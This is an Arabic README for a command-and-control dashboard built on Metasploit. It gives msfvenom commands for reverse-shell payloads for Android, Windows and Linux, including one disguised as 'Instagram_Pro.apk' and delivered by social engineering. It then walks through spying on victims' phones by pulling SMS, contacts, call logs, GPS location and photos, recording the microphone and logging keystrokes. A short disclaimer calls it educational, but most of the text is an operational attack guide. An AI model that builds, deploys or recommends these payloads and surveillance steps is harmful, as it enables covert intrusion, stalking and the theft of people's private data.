# 🔥 HAMZA SKU C2 Dashboard - Professional Edition

## 🎯 نظرة عامة

**HAMZA SKU C2** هو Dashboard احترافي متكامل لإدارة جلسات Metasploit Framework مع واجهة عربية جميلة وسهلة الاستخدام.

### ✨ المميزات الرئيسية:

- 🎨 **تصميم احترافي** - واجهة عربية جميلة وسهلة
- 🔄 **تحديث فوري** - WebSocket للتحديثات اللحظية
- 📊 **إحصائيات شاملة** - Total / Online / Android / Others
- 🎮 **أزرار سريعة** - 16+ أمر جاهز للاستخدام
- 📥 **تحميل الملفات** - نظام تحميل متقدم مع قائمة
- 🔐 **آمن** - نظام مصادقة محكم
- 📝 **سجلات كاملة** - تسجيل جميع الأحداث
- 🧹 **تنظيف تلقائي** - إزالة البيانات القديمة

---

## 📁 هيكل المشروع

```
HAMZA_SKU_PRO/
├── server.py              # Backend Server (Flask + SocketIO)
├── requirements.txt       # Python Dependencies
├── README.md             # هذا الملف
└── templates/
    ├── login.html         # صفحة تسجيل الدخول
    ├── setup.html         # صفحة إعداد Handler
    ├── dashboard.html     # لوحة التحكم الرئيسية
    └── session.html       # صفحة التحكم بالجلسة
```

---

## 🚀 التثبيت والتشغيل

### المتطلبات:

- **Kali Linux** أو أي توزيعة Linux
- **Python 3.8+**
- **Metasploit Framework**
- **متصفح حديث** (Chrome, Firefox)

### 1️⃣ تثبيت المكتبات:

```bash
cd HAMZA_SKU_PRO

# تثبيت المكتبات المطلوبة
pip3 install -r requirements.txt

# أو تثبيتها يدوياً:
pip3 install Flask==2.3.3 Flask-SocketIO==5.3.4 python-socketio==5.9.0 pymetasploit3==2023.10.23.1337 eventlet==0.33.3 Werkzeug==2.3.7
```

### 2️⃣ تشغيل Metasploit RPC:

```bash
# في Terminal منفصل (اتركه مفتوحاً)
msfrpcd -P <MSF_PASSWORD> -S -a 127.0.0.1

# يجب أن تظهر رسالة مثل:
# [*] MSGRPC Service:  127.0.0.1:55553
# [*] MSGRPC Username: msf
# [*] MSGRPC Password: <configured by MSF_PASSWORD>
```

⚠️ **مهم**: لا تغلق هذا Terminal!

### 3️⃣ تشغيل Dashboard:

```bash
# في Terminal جديد
cd HAMZA_SKU_PRO
python3 server.py

# يجب أن ترى:
# [*] Starting HAMZA SKU C2 Dashboard...
# [+] Connected to Metasploit RPC
# * Running on http://0.0.0.0:5000
```

### 4️⃣ فتح المتصفح:

```
URL: http://localhost:5000
Password: configured in .env through ADMIN_PASSWORD_HASH
```

---

## 🎮 دليل الاستخدام

### 1. Setup Handler (الإعدادات):

بعد تسجيل الدخول، ستجد صفحة الإعدادات:

```
LHOST: أدخل IP الخاص بك (مثلاً 192.168.1.100)
LPORT: المنفذ (مثلاً 443 أو 4444)
PAYLOAD: اختر android/meterpreter/reverse_tcp
```

اضغط **"START HANDLER"**

✅ يجب أن ترى: "Handler started successfully"

---

### 2. إنشاء Payload:

```bash
# Android APK
msfvenom -p android/meterpreter/reverse_tcp \
  LHOST=YOUR_IP \
  LPORT=443 \
  -o payload.apk

# Windows EXE
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=YOUR_IP \
  LPORT=443 \
  -o payload.exe

# Linux ELF
msfvenom -p linux/x86/meterpreter/reverse_tcp \
  LHOST=YOUR_IP \
  LPORT=443 \
  -o payload.elf
```

---

### 3. تثبيت على الهدف:

**للأندرويد:**
- انقل `payload.apk` للهاتف
- ثبّت التطبيق (قد تحتاج تفعيل "مصادر غير معروفة")
- افتح التطبيق

**للكمبيوتر:**
- انقل الملف للجهاز المستهدف
- شغّل الملف

---

### 4. Dashboard:

عندما يتصل الهدف، سيظهر تلقائياً في Dashboard:

- 📊 **الإحصائيات**: Total, Online, Android, Others
- 📋 **الجدول**: قائمة بجميع الأجهزة
- 🟢 **الحالة**: متصل / غير متصل
- 🔄 **زر Reload**: تحديث يدوي

اضغط على أي جهاز للدخول إلى صفحة التحكم.

---

### 5. Session Control (التحكم بالجلسة):

#### أ) الأزرار السريعة:

```
💻 System Info     - معلومات النظام
📍 Location        - تحديد الموقع GPS
📸 Screenshot      - التقاط الشاشة
📷 Webcam          - صورة من الكاميرا
💬 Get SMS         - استخراج الرسائل
📞 Contacts        - استخراج جهات الاتصال
📱 Call Log        - سجل المكالمات
📱 App List        - قائمة التطبيقات
🔓 Check Root      - فحص الصلاحيات
📡 WiFi Location   - الموقع من WiFi
📁 Current Dir     - المجلد الحالي
📂 List Files      - عرض الملفات
📷 Photos          - صور الكاميرا
⚙️ Processes       - العمليات الجارية
🌐 Network         - معلومات الشبكة
👤 User ID         - معرف المستخدم
```

#### ب) Terminal:

اكتب أي أمر Meterpreter مباشرة:

```
help              - قائمة الأوامر
sysinfo          - معلومات النظام
getuid           - المستخدم الحالي
pwd              - المجلد الحالي
ls               - عرض الملفات
cd /sdcard       - الانتقال لمجلد
download file    - تحميل ملف
upload file      - رفع ملف
shell            - فتح shell
webcam_snap      - صورة webcam
record_mic       - تسجيل صوت
keyscan_start    - تسجيل لوحة المفاتيح
```

#### ج) تحميل الملفات:

```
1. أدخل مسار الملف:
   /sdcard/DCIM/photo.jpg

2. اضغط "Download"

3. سيظهر في قائمة التحميلات

4. الملفات محفوظة في مجلد downloads/
```

---

## 🔧 الإعدادات المتقدمة

### تغيير كلمة المرور:

1. افتح `server.py`
2. ابحث عن `CORRECT_HASH`
3. احسب hash جديد:

```python
import hashlib
password = "YOUR_NEW_PASSWORD"
hash_value = hashlib.sha256(password.encode()).hexdigest()
print(hash_value)
```

4. استبدل القيمة في `CORRECT_HASH`

---

### تغيير المنفذ:

في نهاية `server.py`:

```python
socketio.run(app, host='0.0.0.0', port=5000)  # غيّر 5000
```

---

### تفعيل HTTPS:

```python
socketio.run(
    app, 
    host='0.0.0.0', 
    port=443,
    certfile='cert.pem',
    keyfile='key.pem'
)
```

---

## 📊 الميزات التقنية

### 1. منع التكرار:

```javascript
// في dashboard.html
let knownSessions = new Set();

// يمنع ظهور نفس الجهاز مرتين
```

### 2. حذف تلقائي:

```python
# في server.py - cleanup_old_data()
# يحذف الجلسات القديمة (30+ دقيقة)
```

### 3. WebSocket:

```python
# تحديثات فورية بدون polling
socketio.emit('new_session', data, broadcast=True)
```

### 4. Thread Safety:

```python
# استخدام locks للعمليات المتزامنة
threading.Lock()
```

### 5. Logging:

```python
# سجلات كاملة في logs/hamza_sku.log
logger.info("Event logged")
```

---

## 🐛 استكشاف الأخطاء

### المشكلة: "Failed to connect to Metasploit RPC"

**الحل:**

```bash
# 1. تأكد من تشغيل msfrpcd
ps aux | grep msfrpcd

# 2. إذا لم يعمل، أعد تشغيله
pkill msfrpcd
msfrpcd -P <MSF_PASSWORD> -S -a 127.0.0.1

# 3. تأكد من المنفذ
netstat -tulpn | grep 55553
```

---

### المشكلة: "Handler failed to start"

**الحل:**

```bash
# 1. تحقق من الـ IP
ifconfig  # أو ip addr

# 2. تأكد من المنفذ متاح
netstat -tulpn | grep YOUR_PORT

# 3. جرب منفذ آخر (443, 4444, 8080)
```

---

### المشكلة: "Session not appearing"

**الحل:**

```bash
# 1. تأكد من نفس الشبكة
ping TARGET_IP

# 2. تحقق من Firewall
sudo ufw status

# 3. جرب بدون تشفير SSL
# في msfvenom استخدم reverse_tcp بدلاً من reverse_https
```

---

### المشكلة: "Cannot download files"

**الحل:**

```bash
# 1. تأكد من صلاحيات المجلد
chmod 777 downloads/

# 2. تحقق من المساحة المتاحة
df -h

# 3. تحقق من مسار الملف صحيح
# استخدم pwd في الجلسة أولاً
```

---

## 📝 أمثلة عملية

### مثال 1: اختراق Android

```bash
# 1. إنشاء Payload
msfvenom -p android/meterpreter/reverse_tcp \
  LHOST=192.168.1.100 \
  LPORT=443 \
  -o Instagram_Pro.apk

# 2. إرسال للهدف (Social Engineering)

# 3. عند التثبيت والفتح → Session!

# 4. في Dashboard:
اضغط على الجهاز

# 5. في Session Control:
- اضغط "Location" → GPS
- اضغط "Get SMS" → الرسائل
- اضغط "Screenshot" → الشاشة
```

---

### مثال 2: استخراج الصور

```bash
# 1. في Terminal:
ls /sdcard/DCIM/

# 2. قائمة الصور تظهر

# 3. في File Download:
/sdcard/DCIM/photo_001.jpg
→ Download

# 4. الصورة محفوظة في downloads/
```

---

### مثال 3: تسجيل صوت

```bash
# في Terminal:
record_mic -d 30

# ينتظر 30 ثانية...

# بعدها:
download recording.wav

# الملف في downloads/
```

---

## ⚠️ تحذيرات قانونية

⚠️ **هذا المشروع للأغراض التعليمية والبحثية فقط!**

- ❌ استخدامه على أجهزة لا تملكها **غير قانوني**
- ❌ قد تواجه **عقوبات جنائية** عند سوء الاستخدام
- ✅ استخدمه فقط على **أجهزتك الشخصية**
- ✅ أو في **بيئة مخبرية معتمدة**

**المطور غير مسؤول عن أي استخدام غير قانوني!**

---

## 🎓 التعلم والتطوير

### موارد مفيدة:

- 📚 [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)
- 📚 [Meterpreter Commands](https://www.offensive-security.com/metasploit-unleashed/meterpreter-basics/)
- 📚 [Flask Documentation](https://flask.palletsprojects.com/)
- 📚 [Socket.IO Documentation](https://socket.io/docs/)

---

## 🤝 المساهمة

لتحسين المشروع:

1. Fork المشروع
2. أضف ميزاتك
3. اختبر جيداً
4. أرسل Pull Request

---

## 📞 الدعم

للمساعدة أو الإبلاغ عن مشاكل:

- 📧 Email: [حسب رغبتك]
- 💬 Telegram: [حسب رغبتك]
- 🐛 Issues: [حسب رغبتك]

---

## 📜 الترخيص

هذا المشروع للاستخدام **التعليمي والبحثي فقط**.

---

## ✅ Checklist للتشغيل

- [ ] Python 3.8+ مثبت
- [ ] Metasploit Framework مثبت
- [ ] المكتبات مثبتة (requirements.txt)
- [ ] msfrpcd يعمل
- [ ] server.py يعمل
- [ ] دخلت للموقع (localhost:5000)
- [ ] تم تكوين كلمة مرور المسؤول في .env
- [ ] Handler شغال
- [ ] Payload جاهز
- [ ] كل شيء يعمل! 🎉

---

## 🎉 الخلاصة

**HAMZA SKU C2** هو Dashboard احترافي متكامل لإدارة Metasploit بواجهة عربية جميلة.

### المميزات:
✅ تصميم احترافي
✅ تحديثات فورية
✅ أزرار سريعة
✅ تحميل ملفات
✅ سجلات كاملة
✅ آمن ومستقر

---

**Made with ❤️ by HAMZA SKU**

*For Educational Purposes Only - Use Responsibly*

🔥 **Professional. Real. Working.** 🔥
